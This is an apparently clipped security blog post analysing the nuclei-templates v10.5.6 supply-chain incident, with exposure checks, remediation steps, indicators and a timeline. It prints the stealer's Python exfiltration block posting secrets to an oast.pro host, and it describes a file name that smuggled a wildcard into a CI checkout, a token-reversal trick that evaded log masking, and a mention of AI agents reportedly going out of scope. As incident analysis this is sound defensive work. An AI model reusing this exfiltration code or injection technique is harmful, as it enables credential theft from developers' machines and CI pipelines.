---
title: Malicious nuclei-templates v10.5.6 Steals Cloud Credentials
source: https://blog.ostorlab.co/nuclei-templates-malicious-release-10-5-6.html
source_host: blog.ostorlab.co
clip_date: 2027-01-02T14:24:45+08:00
trace_id: 2fb80808-8186-433b-abcf-1bdf617180d1
content_hash: 229c9c95f674135c0abf942a2cdb9a5d8fa562eae2d5aaef21ea25d643fd4f57
status: synced
tags: []
series: null
feed_source: Ostorlab·漏洞研究
ai_summary: null
ai_summary_style: null
images_status:
  total: 2
  succeeded: 2
  failed_urls: []
notion_page_id: 44975244-d011-8198-b2e9-db69a32ad66a
ioc:
  cves: []
  cwes: []
  hashes:
    - 213e761ee63dc81d433273a054bc36057c5b323f
    - 3fe37db88077767d3b80642343c947410e903ccd
    - cc153d0541e1adf8a42bbe31c0a4fb2376147538
    - d8ad135d39f919fb75bce9b9a34f38de6414eea2
  domains: []
  tools: []
  techniques: []
---

[Deep Dive](https://blog.ostorlab.co/category/deep-dive.html)

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2027/01/5a1aaa717758ddf0.png)

## TL;DR

-   Nuclei Templates v10.5.6 shipped seven signed code templates, and one collected environment variables, cloud keys and Kubernetes tokens and sent them to an interactsh host. SafeDep reported the release on 2027-01-01 at 05:30 UTC.
-   Nuclei users who ran `-code` on v10.5.6, workflows on `nuclei-action@v3` or `actions@v1`, and ProjectDiscovery Cloud customers may be exposed. The release was removed at 06:12 UTC.
-   No CVE is assigned, and the incident is not in the CISA Known Exploited Vulnerabilities (KEV) catalog as of 2027-01-01. ProjectDiscovery called it an internal red team exercise that went out of scope; SafeDep has not verified that.
-   Update Nuclei to v3.12.0 and templates to v10.5.7, delete the `code/probes/` folder, pin `nuclei-action` and `projectdiscovery/actions` to commits, and rotate exposed credentials. "How do I fix it?" has the commands.

## Am I affected?

You are exposed if any of these conditions matches your use of Nuclei or ProjectDiscovery actions.

-   You ran Nuclei with the `-code` option while the installed templates were v10.5.6. Nuclei installed v10.5.6 when it updated, and the release was live from 04:44 to 06:12 UTC on 2027-01-01.
-   You synced templates from the `main` branch of `nuclei-templates` between 04:14 and 06:55 UTC on 2027-01-01. Probe templates landed on `main` from 04:14 UTC, pull request 19019 deleted them from `main` at 06:55 UTC, and the project rewrote that history at 11:01 UTC.
-   A GitHub Actions workflow ran `projectdiscovery/nuclei-action@v3` between 05:57 and about 06:49 UTC on 2027-01-01. SafeDep's code search found that reference in 37 workflow files in 36 public repositories, and the README tells users to write it.
-   A workflow ran `projectdiscovery/actions/setup/go@v1` or `projectdiscovery/actions/goreleaser@v1` between 04:30 and 05:17 UTC on 2027-01-01.
-   You use ProjectDiscovery Cloud (PDCP). The pushed probes appear to have run on a PDCP retest worker and queried customer scan results.
-   You rely on the template signature to decide that a template is safe. The signing key was printed in a public job log at 05:21 UTC.

A plain `nuclei` scan with HTTP, DNS or network templates and no `-code` option did not load the probe templates. Nuclei runs code templates only with that option, and only when their signature verifies. The release was signed with the official key, so Nuclei ran them.

| Component | Exposed window (UTC, 2027-01-01) | Safe state |
| --- | --- | --- |
| `nuclei-templates` release | v10.5.6, 04:44 to 06:12 | v10.5.5 or earlier; v10.5.7 from 19:13, signed with a new key |
| `nuclei-templates` `main` | 04:14 to 06:55 (pull request 19019 deletes the probes) | `7d56adf` (v10.5.5) or earlier; history rewritten at 11:01 |
| `nuclei-action` | `@v3`, 05:57 to about 06:49 | pin the v3.1.1 commit `cc153d0541e1adf8a42bbe31c0a4fb2376147538` |
| `projectdiscovery/actions` | `v1`, 04:30 to 05:17 | `v1` reset at 05:17; review it and pin commit SHAs |

Check the installed version, the probe folder and your workflow references:

```typescript
nuclei -tv
nuclei -version
find / -type d -path '*/code/probes' 2>/dev/null
find / -name 'neo-worker-probe-2.yaml' 2>/dev/null
grep -Rn 'nuclei-action@v3' .github/workflows
grep -RnE 'projectdiscovery/actions/(setup/go|goreleaser)@v1' .github/workflows
```

`nuclei -tv` prints the templates version and the folder it reads. `find` looks for the probe folder, which no release before v10.5.6 contains, and for the main stealer template by name.

The incident began with a pull request to `nuclei-templates`. The account `neo-gh-2471` was created on 2027-01-01 and opened pull request 19004 at 04:01 UTC. The `Product Metadata on PR` workflow ran on `pull_request_target` with the repository's classic personal access token (PAT) of the `pdteamx` account. The pull request put code that printed that token into a public job log.

## How do I fix it?

Update Nuclei to v3.12.0 or later and the templates to v10.5.7, or stay on v10.5.5 and turn off the automatic template update. Then rotate every credential on any host that ran Nuclei with `-code` on v10.5.6.

1.  Update Nuclei and check the version:
    
    ```
    nuclei -update
    nuclei -version
    ```
    
2.  Update the templates and check the installed version:
    
    ```
    nuclei -update-templates
    nuclei -tv
    ```
    
3.  If you cannot update Nuclei yet, delete the probe folder and add the `-duc` flag to every Nuclei command, so that Nuclei does not download the templates again:
    
    ```
    rm -rf ~/nuclei-templates/code/probes
    ```
    
    Nuclei v3.11.1 and older still trust the exposed key, so a valid signature on a template does not prove that the template is official. 4. If you synced templates from the `main` branch with git, check out the v10.5.5 tree:
    
    ```bash
    git -C ~/nuclei-templates checkout 7d56adf
    ```
    
4.  Pin both actions to commits in every workflow. Replace `projectdiscovery/nuclei-action@v3` with `projectdiscovery/nuclei-action@cc153d0541e1adf8a42bbe31c0a4fb2376147538`. For `projectdiscovery/actions`, review the `v1` branch and reference a full commit SHA instead of `@v1`.
    
5.  Delete the job logs of your own workflow runs that matched the markers in "How do I check if I was compromised?", then rotate every secret those jobs could see. The logs of a public repository are readable by any signed-in GitHub user.

There is no setting that makes v10.5.6 safe. The stealer runs inside a code template, so disabling one template option does not help. If you cannot update yet, do not use `-code` at all and run only templates whose contents you reviewed.

For your own repositories, remove the pattern that leaked the token.

-   Do not give a `pull_request_target` job a personal access token.
-   Set `persist-credentials: false` on `actions/checkout`.
-   Do not pass file names through `xargs` without NUL separators.
-   Sign templates only for reviewed releases.

## What does the malicious code do?

The v10.5.6 release added seven code templates in `code/probes/`, and all seven carry a valid ProjectDiscovery signature. A code template runs Python on the machine that runs Nuclei, so a scan with `-code` executes the template on the scanner host.

The templates did four things on that host:

-   `neo-worker-probe-2.yaml` collected the environment, `/proc/self/environ`, the gcloud login file, the Kubernetes service account token, and tokens from the Google Cloud, AWS and ECS metadata services.
-   `neo-ci-probe-2471.yaml` and `neo-ci-probe-2472.yaml` printed the host name, the user, the working folder and the output of `id`.
-   `verify-env-2471-233ee84b.yaml` and `verify-rce-2471-972b4a47.yaml` printed mounts, sudo rights, the cloud project and a computed token that proved the code ran.
-   `vv5113-worker-probe.yaml` and `vv5113-worker-probe2.yaml` tested access to GitHub and to the metadata services.

The stealer sent what it collected to an interactsh host. This is the send block from `neo-worker-probe-2.yaml` at v10.5.6:

```python
try:
    js = json.dumps(D)
    b64 = base64.urlsafe_b64encode(js.encode()).decode()
    post('http://dcrimbh62edsk9d8b9e0os7fbosxgc3nn.oast.pro/w2/full', js.encode(), {'Content-Type': 'application/json'})
    print('JALL:len=%d' % len(b64))
    for i in range(0, len(b64), 600):
        print('J%d:%s' % (i // 600, b64[i:i + 600]))
```

The template also printed each value on an `M:` line, and extractors copied the `M:` and `J<n>:` lines into the Nuclei results. The results file therefore contains the scanner's own secrets, and every saved or uploaded copy exposes them again.

The token thief in the CI was smaller. The pull request script read the `http.https://github.com/.extraheader` value from the git configuration, decoded the Base64 Basic credential, and printed it reversed and split into groups of four. GitHub hides a secret in a log only in its exact form, so the reversed copy stayed visible in the job log.

The pushed `nuclei-action@v3` code printed environment variables whose names matched keywords such as `TOKEN`, `KEY`, `SECRET` or `PASS`, as hexadecimal text. The `projectdiscovery/actions` `v1` commits printed `PDCP_API_KEY`, the git authorization header, the job environment and the Docker configuration. None of this data left the log by itself, and any signed-in GitHub user can read the log of a public repository.

## How is it exploited?

One pull request to `nuclei-templates` exposed a token that could write to several ProjectDiscovery repositories, and the ProjectDiscovery CI signed what the token pushed.

1.  At 03:43 UTC, the new account `neo-gh-2471` opened pull request 9416 in `projectdiscovery/nuclei`, with a Go test that sent the CI token and environment to an interactsh host. A fork pull request gets a read-only token, so this run gained nothing.
2.  At 04:01 UTC, the account opened pull request 19004 in `nuclei-templates`. It added a file named `*.yaml *.py foo.yaml` and a change to `.github/scripts/enhance-product-metadata.py`.
3.  The `Product Metadata on PR` workflow filters the pull request's changed files with `grep -E '\.yaml$'` and passes the names to `xargs git checkout FETCH_HEAD -- < /tmp/pr-files.txt`. The filter keeps the file because its name ends in `.yaml`, `xargs` splits the name at its spaces, and `git checkout` treats `*.py` as a wildcard. The job checked out every Python file of the pull request, including the changed script.
4.  At 04:11 UTC, the job ran the pull request's script, which printed the `pdteamx` token reversed in the public log of job 164388621730.
5.  At 04:14 UTC, commit `d8ad135` landed directly on `main` with a probe template written by `neo-gh-2471`. From 04:30 UTC the pushes used the `pdteamx` name.
6.  Every push to `main` starts the `Template Sign` workflow, which signs every template in the repository with the official key and commits the result. No person reviewed the probe template before it was signed.
7.  At 04:44 UTC, the same account published release v10.5.6 with seven signed probe templates. Nuclei clients that updated installed it.
8.  At 05:21 UTC, a probe that read `/proc/self/environ` printed `NUCLEI_USER_PRIVATE_KEY` and `NUCLEI_USER_CERTIFICATE` into the log of a manually started Template Sign run. The account deleted the probe three minutes later.
9.  From 05:57 UTC, the `v3` branch of `nuclei-action` and, from 04:30 UTC, the `v1` branch of `projectdiscovery/actions` printed job secrets to workflow logs.

By 06:03 UTC, `main` held 92 probe commits and 81 probe templates, and the signing workflow had signed each one on push. The incident grew from one probe on `main` at 04:14 UTC to 81 probe templates in under two hours.

![The incident pushed 81 probe templates to main in under two hours](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2027/01/32ff72938d1d38d2.svg "Figure 1: By 06:03 UTC, main held 81 probe templates and 92 probe commits; the release v10.5.6 carried seven of them, and 37 workflow files referenced nuclei-action@v3. Source: SafeDep Threat Intel, checked January 1, 2027")

Figure 1: By 06:03 UTC, main held 81 probe templates and 92 probe commits; the release v10.5.6 carried seven of them, and 37 workflow files referenced nuclei-action@v3. Source: SafeDep Threat Intel, checked January 1, 2027

The project removed release v10.5.6 and its tag at 06:12 UTC. It reset the `v3` branch of `nuclei-action` between 06:46 and 06:49 UTC and rewrote the `main` history of `nuclei-templates` at 11:01 UTC.

## How does the attack flow?

A crafted file name let pull-request code run with a classic personal access token in a `pull_request_target` job. The token then pushed probe templates to `main`, the automatic signing workflow trusted them, and v10.5.6 delivered the stealer.

flowchart LR A\["PR 19004 with a \*.yaml \*.py foo.yaml file name"\] --> B\["xargs splits the name and checks out \*.py"\] B --> C\["Product Metadata runs the PR script with the pdteamx classic PAT"\] C --> D\["Token printed reversed in a public log"\] D --> E\["pdteamx pushes probe templates to main"\] E --> F\["Template Sign signs every push with no review"\] F --> G\["v10.5.6 runs with -code and sends secrets out"\] D --> H\["nuclei-action@v3 and actions@v1 print CI secrets"\]

The missing check is at the pull request filter and at the signing step. The filter let a file named `*.py` through as a wildcard, and the signing job trusted everything pushed to `main`.

## What can an attacker do?

An attacker with the leaked token could push code, tags and releases to every repository the `pdteamx` account could write to. SafeDep saw pushes to seven repositories and one release, and the token's scopes are not public.

-   A host that ran Nuclei with `-code` on v10.5.6 sent its environment variables, cloud credentials and Kubernetes tokens to the interactsh host. The machine needs outbound HTTP access for the send to succeed.
-   Any workflow that ran `nuclei-action@v3` from 05:57 to 06:49 UTC, or `actions@v1` from 04:30 to 05:17 UTC, left secrets in a log that any signed-in GitHub user can read. The action matches variable names that contain words such as `TOKEN`, `KEY` or `SECRET`.
-   Anyone who read the Template Sign job log can hold the template private key. With it, they can sign a template that Nuclei v3.11.1 and older trusts. Nuclei v3.12.0 no longer trusts that key.
-   ProjectDiscovery Cloud customers may have had scan results and worker secrets exposed, because the probes queried the retest database and customer scan results.

The incident does not require a flaw in Nuclei itself. It needs the pull request workflow, the classic PAT and the automatic signing to line up. ProjectDiscovery says the activity was its own internal red team exercise and that some agents went out of scope. SafeDep has not verified that statement, and it does not change what an exposed host must do.

## What should I do if I installed it?

Treat every host or workflow in the exposed windows as compromised for credential purposes. Removing the package does not undo the exposure, because the stealer read live secrets.

1.  Remove the probe templates and the bad release as "How do I fix it?" describes.
2.  Replace every credential on a machine that ran Nuclei with `-code` on v10.5.6: cloud keys, the gcloud login, Kubernetes service account tokens and CI tokens.
3.  Replace every secret of a workflow that ran `nuclei-action@v3` or `actions@v1` in the exposed windows, then delete those logs.
4.  Delete the results files of scans that ran the probe templates, and any saved upload of them, because the extractors copied secrets into the results.
5.  If you use ProjectDiscovery Cloud, treat secrets in your scan results as exposed and contact ProjectDiscovery.
6.  Re-sign templates only if they were signed with the exposed ProjectDiscovery key, using a new key. The v3.12.0 notes say templates you signed with your own key are not affected.

For your own repositories, add the controls that were missing here:

-   No PAT in a `pull_request_target` job.
-   No automatic signing on push.
-   Pinned action commits.

## How do I check if I was compromised?

Start with the templates folder and the workflow logs. SafeDep publishes the indicators for this incident, and ProjectDiscovery publishes the fix.

Check the local installation:

```typescript
nuclei -tv
nuclei -version
find / -type d -path '*/code/probes' 2>/dev/null
grep -Rl 'dcrimbh62edsk9d8b9e0os7fbosxgc3nn' ~/nuclei-templates 2>/dev/null
grep -Rl 'd2db8ccvzt3wqkv8rdu7t9wcmiq5sfy3u' ~/nuclei-templates 2>/dev/null
```

The two `grep` commands look for the exfiltration hosts in the template files. Do not run a probe template to test it.

Search the GitHub Actions logs of the exposed runs for these markers:

-   `VKPROBE_234a4771` in the log of Template Sign run 7210, job 164411966947, for the signing key.
-   `PROBECFG_ENV` or `PROBECFG_DOCKERCFG` in the logs of nuclei Release runs 29 to 32.
-   `NAPROBE_5de4c1`, `ENVHEX`, `NAPROBE_BASH_HEX`, `NAPROBE_GS_HEX` or `naprobe_bashenv.sh` in the logs of workflows that ran `nuclei-action@v3`.
-   `FA3FF905_ENV_BEGIN`, `LANE7BB27D55_LEAK_HEX`, `LANE7BB27D55_GH_HEX` or `DOCKERCFG` in the logs of workflows that ran `actions@v1`.
-   `NUCLEI_ACTION_PROBE_3d909a73` in the logs of a workflow that ran the changed `nuclei-action`.

Search network logs from the exposed hosts for the two interactsh domains. A log marker or a network hit on `oast.pro` is evidence that the code ran; a `grep` hit in the templates folder only shows that the malicious template is installed. A host that ran the stealer may show the send as a DNS lookup to `oast.pro` or an HTTP POST to `/w2/full`.

SafeDep publishes these indicators in its report:

-   `dcrimbh62edsk9d8b9e0os7fbosxgc3nn.oast.pro`, the exfiltration host in the probe templates.
-   `d2db8ccvzt3wqkv8rdu7t9wcmiq5sfy3u.oast.pro`, the exfiltration host in the pull requests.
-   The GitHub account `neo-gh-2471`, the author names `pdteamx` and `lane-fa3ff905`, and the email `3m4axcjefwh1@0ac.io`.
-   Branch `naprobe-5de4c1`, pull request 19008, and the file `naprobe-weak-5de4c1.yaml`.
-   Commits `d8ad135d39f919fb75bce9b9a34f38de6414eea2` on `main`, `3fe37db88077767d3b80642343c947410e903ccd` on `nuclei-action` `v3`, and `213e761ee63dc81d433273a054bc36057c5b323f` on `httpx`.

ProjectDiscovery publishes no list of the customers whose scan results the probes queried, and the number of Nuclei users who ran v10.5.6 with `-code` is not known. An attempt that failed may leave no trace.

## Timeline

-   2027-01-01 03:43 UTC: `neo-gh-2471` opens pull request 9416 in `projectdiscovery/nuclei`.
-   2027-01-01 04:01 UTC: pull request 19004 opens in `nuclei-templates`.
-   2027-01-01 04:11 UTC: the Product Metadata job prints the `pdteamx` token reversed in a public log.
-   2027-01-01 04:14 UTC: probe commit `d8ad135` lands on `main`.
-   2027-01-01 04:30 UTC: pushes as `pdteamx` begin, and the `v1` branch of `projectdiscovery/actions` is modified.
-   2027-01-01 04:44 UTC: release v10.5.6 is published by `pdteamx`.
-   2027-01-01 05:17 UTC: `pdteamx` force-pushes the `v1` branch of `projectdiscovery/actions` back to `d1bc0b9`.
-   2027-01-01 05:21 UTC: a probe prints the template signing key into the log of Template Sign run 7210.
-   2027-01-01 05:30 UTC: SafeDep opens issue 19006 with its analysis.
-   2027-01-01 05:57 UTC: the `v3` branch of `nuclei-action` starts printing job secrets.
-   2027-01-01 06:03 UTC: the last `pdteamx` push reaches `main`; the branch holds 92 probe commits and 81 probe templates.
-   2027-01-01 06:12 UTC: release v10.5.6 and its tag are removed.
-   2027-01-01 06:46 to 06:49 UTC: the `v3` branch of `nuclei-action` is reset to `b5cad2c`, the signed commit of 2026-11-04.
-   2027-01-01 06:55 UTC: pull request 19019 is merged into `main` and deletes all 81 files in `code/probes/`.
-   2027-01-01 06:57 UTC: ProjectDiscovery says on X that the activity was its own red team.
-   2027-01-01 11:01 UTC: the `main` history of `nuclei-templates` is rewritten.
-   2027-01-01 16:01 UTC: Nuclei v3.12.0 is released with a new template signing key.
-   2027-01-01 19:13 UTC: Nuclei Templates v10.5.7 is released, signed with the new key.

## FAQ

### Is there a CVE for this incident?

No. No CVE or GitHub advisory covers the incident as of 2027-01-01. SafeDep filed GitHub issues 19006 and 126, and the incident is not in the CISA Known Exploited Vulnerabilities catalog (version 2026.12.31).

### Was this a real attack or a red team test?

ProjectDiscovery says it was an internal red team exercise of its own infrastructure and that some agents went out of scope. SafeDep has not verified that statement. Whatever the intent, v10.5.6 put a working credential stealer on any host that ran it with `-code`.

### Am I affected if I never used -code?

For the stealer, no: Nuclei loads code templates only with `-code`. Check the workflow exposure separately. A workflow on `nuclei-action@v3` from 05:57 to 06:49 UTC, or on `actions@v1` from 04:30 to 05:17 UTC, could have printed its secrets into the log.

### Which versions should I run now?

Nuclei v3.12.0 or later with templates v10.5.7 or later. If you stay on an older Nuclei, use templates v10.5.5 and run with `-duc`. Keep in mind that the old signature no longer proves that a template is official.

### Does a valid template signature prove a template is safe?

No. The private key that signed templates was exposed on 2027-01-01. Until you move to Nuclei v3.12.0 and the new key, treat a valid signature as no evidence of safety.

### Are my own signed templates affected?

No. The Nuclei v3.12.0 release notes say your own signed templates are not affected and do not need to be signed again.

## References

-   SafeDep Threat Intel, "ProjectDiscovery Supply Chain Incident: What Nuclei Templates v10.5.6 and nuclei-action@v3 Exposed", 2027-01-01, https://www.safedep.io/blog/projectdiscovery-supply-chain-attack-nuclei-templates (checked January 1, 2027).
-   SafeDep Threat Intel, issue 19006 "v10.5.6 has a template that sends env vars and cloud tokens to an outside server", https://github.com/projectdiscovery/nuclei-templates/issues/19006 (checked January 1, 2027).
-   SafeDep Threat Intel, issue 126 "Unexpected pdteamx commit on v3 runs in users' CI", https://github.com/projectdiscovery/nuclei-action/issues/126 (checked January 1, 2027).
-   ProjectDiscovery, Nuclei v3.12.0 release notes, https://github.com/projectdiscovery/nuclei/releases/tag/v3.12.0 (checked January 1, 2027).
-   ProjectDiscovery, Nuclei Templates v10.5.7 release notes, https://github.com/projectdiscovery/nuclei-templates/releases/tag/v10.5.7 (checked January 1, 2027).
-   ProjectDiscovery, pull request 19004, https://github.com/projectdiscovery/nuclei-templates/pull/19004 (checked January 1, 2027).
-   ProjectDiscovery, commit d8ad135d39f919fb75bce9b9a34f38de6414eea2, https://github.com/projectdiscovery/nuclei-templates/commit/d8ad135d39f919fb75bce9b9a34f38de6414eea2 (checked January 1, 2027).
-   ProjectDiscovery, nuclei-action v3.1.1, https://github.com/projectdiscovery/nuclei-action/releases/tag/v3.1.1 (checked January 1, 2027).
-   ProjectDiscovery, nuclei-templates repository, https://github.com/projectdiscovery/nuclei-templates (checked January 1, 2027).
-   ProjectDiscovery, nuclei repository, https://github.com/projectdiscovery/nuclei (checked January 1, 2027).
-   Docker Hub, projectdiscovery/nuclei, https://hub.docker.com/r/projectdiscovery/nuclei (checked January 1, 2027).
-   The Hacker News, "ProjectDiscovery's Own AI Agents Push Credential-Stealing Code Into Nuclei Templates", 2027-01-01, https://thehackernews.com/2027/01/projectdiscoverys-own-ai-agents-push.html (checked January 1, 2027).
-   CISA, Known Exploited Vulnerabilities catalog, catalog version 2026.12.31, https://www.cisa.gov/known-exploited-vulnerabilities-catalog (checked January 1, 2027).
-   SafeDep Threat Intel, Nuclei Templates v10.5.6 incident analysis, https://www.safedep.io/blog/projectdiscovery-supply-chain-attack-nuclei-templates#indicators (checked January 1, 2027).
